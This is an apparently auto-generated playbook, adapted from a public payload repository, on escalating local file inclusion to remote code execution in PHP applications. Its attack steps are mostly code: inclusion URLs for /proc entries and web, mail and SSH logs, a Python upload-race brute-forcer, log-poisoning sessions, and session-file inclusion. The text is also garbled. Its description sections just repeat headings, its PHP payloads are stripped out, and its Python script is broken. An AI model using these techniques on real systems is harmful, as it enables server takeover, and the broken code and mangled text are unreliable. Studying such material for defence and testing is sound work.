# LFI to RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EBD8A919368AE814`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: File Inclusion/LFI-to-RCE.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/LFI-to-RCE.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

LFI to RCE via /proc/*/fd LFI to RCE via /proc/self/environ LFI to RCE via iconv LFI to RCE via upload LFI to RCE via upload (race) LFI to RCE via upload (FindFirstFile) LFI to RCE via phpinfo() LFI to RCE via controlled log file RCE via SSH RCE via Mail RCE via Apache logs LFI to RCE via PHP sessions LFI to RCE via PHP PEARCMD LFI to RCE via Credentials Files

## Concept

LFI to RCE via /proc/*/fd LFI to RCE via /proc/self/environ LFI to RCE via iconv LFI to RCE via upload LFI to RCE via upload (race) LFI to RCE via upload (FindFirstFile) LFI to RCE via phpinfo() LFI to RCE via controlled log file RCE via SSH RCE via Mail RCE via Apache logs LFI to RCE via PHP sessions LFI to RCE via PHP PEARCMD LFI to RCE via Credentials Files

## Objective

Reproduce the documented solution for LFI to RCE and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- LFI to RCE via /proc/*/fd
- LFI to RCE via /proc/self/environ
- LFI to RCE via upload
- LFI to RCE via upload (race)

## Tools

curl, python, strings, file, hashcat, john, docker

## Phases

### exploitation: LFI to RCE via /proc/*/fd

1. Upload a lot of shells (for example : 100) 2. Include /proc/$PID/fd/$FD where $PID is the PID of the process and $FD the filedescriptor. Both of them can be bruteforced.

```bash
http://example.com/index.php?page=/proc/$PID/fd/$FD
```

### exploitation: LFI to RCE via /proc/self/environ

Like a log file, send the payload in the User-Agent header, it will be reflected inside the /proc/self/environ file

```bash
GET vulnerable.php?filename=../../../proc/self/environ HTTP/1.1
User-Agent:
```

### exploitation: LFI to RCE via upload

If you can upload a file, just inject the shell payload in it (e.g : ). In order to keep the file readable it is best to inject into the metadata for the pictures/doc/pdf

```bash
http://example.com/index.php?page=path/to/uploaded/file.png
```

### exploitation: LFI to RCE via upload (race)

Upload a file and trigger a self-inclusion. Repeat the upload a shitload of time to: increase our odds of winning the race increase our guessing odds Bruteforce the inclusion of /tmp/[0-9a-zA-Z]{6} Enjoy our shell.

```python
import itertools
import requests
import sys

print('[+] Trying to win the race')
f = {'file': open('shell.php', 'rb')}
for _ in range(4096 * 4096):
    requests.post('http://target.com/index.php?c=index.php', f)

print('[+] Bruteforcing the inclusion')
for fname in itertools.combinations(string.ascii_letters + string.digits, 6):
    url = 'http://target.com/index.php?c=/tmp/php' + fname
    r = requests.get(url)
    if 'load average' in r.text:  # <?php echo system('uptime');
        print('[+] We have got a shell: ' + url)
        sys.exit(0)

print('[x] Something went wrong, please try again')
```

### exploitation: LFI to RCE via controlled log file

Just append your PHP code into the log file by doing a request to the service (Apache, SSH..) and include the log file.

```bash
http://example.com/index.php?page=/var/log/apache/access.log
http://example.com/index.php?page=/var/log/apache/error.log
http://example.com/index.php?page=/var/log/apache2/access.log
http://example.com/index.php?page=/var/log/apache2/error.log
http://example.com/index.php?page=/var/log/nginx/access.log
http://example.com/index.php?page=/var/log/nginx/error.log
http://example.com/index.php?page=/var/log/vsftpd.log
http://example.com/index.php?page=/var/log/sshd.log
http://example.com/index.php?page=/var/log/mail
http://example.com/index.php?page=/var/log/httpd/error_log
http://example.com/index.php?page=/usr/local/apache/log/error_log
http://example.com/index.php?page=/usr/local/apache2/log/error_log
```

### exploitation: RCE via SSH

Try to ssh into the box with a PHP code as username . Then include the SSH log files inside the Web Application.

```bash
ssh @{target_ip}
```

### exploitation: RCE via SSH (command 2)

Try to ssh into the box with a PHP code as username . Then include the SSH log files inside the Web Application.

```bash
http://example.com/index.php?page=/var/log/auth.log&cmd=id
```

### exploitation: RCE via Mail

First send an email using the open SMTP then include the log file located at http://example.com/index.php?page=/var/log/mail. In some cases you can also send the email with the mail command line.

```bash
root@kali:~# telnet {target_ip}. 25
Trying {target_ip}....
Connected to {target_ip}..
Escape character is '^]'.
220 straylight ESMTP Postfix (Debian/GNU)
helo ok
250 straylight
mail from: mail@example.com
250 2.1.0 Ok
rcpt to: root
250 2.1.5 Ok
data
354 End data with .
subject: 
data2
.
```

### exploitation: RCE via Mail (command 2)

First send an email using the open SMTP then include the log file located at http://example.com/index.php?page=/var/log/mail. In some cases you can also send the email with the mail command line.

```bash
mail -s "" www-data@{target_ip}. < /dev/null
```

### exploitation: RCE via Apache logs

Poison the User-Agent in access logs: Note: The logs will escape double quotes so use single quotes for strings in the PHP payload. Then request the logs via the LFI and execute your command.

```bash
curl http://example.org/ -A ""
```

### exploitation: RCE via Apache logs (command 2)

Poison the User-Agent in access logs: Note: The logs will escape double quotes so use single quotes for strings in the PHP payload. Then request the logs via the LFI and execute your command.

```bash
curl http://example.org/test.php?page=/var/log/apache2/access.log&cmd=id
```

### exploitation: LFI to RCE via PHP sessions

Check if the website use PHP Session (PHPSESSID) In PHP these sessions are stored into /var/lib/php5/sess_[PHPSESSID] or /var/lib/php/sessions/sess_[PHPSESSID] files Set the cookie to Use the LFI to include the PHP session file

```javascript
Set-Cookie: PHPSESSID=i56kgbsq9rm8ndg3qbarhsbm27; path=/
Set-Cookie: user=admin; expires=Mon, 13-Aug-2018 20:21:29 GMT; path=/; httponly
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `File Inclusion/LFI-to-RCE.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/LFI-to-RCE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
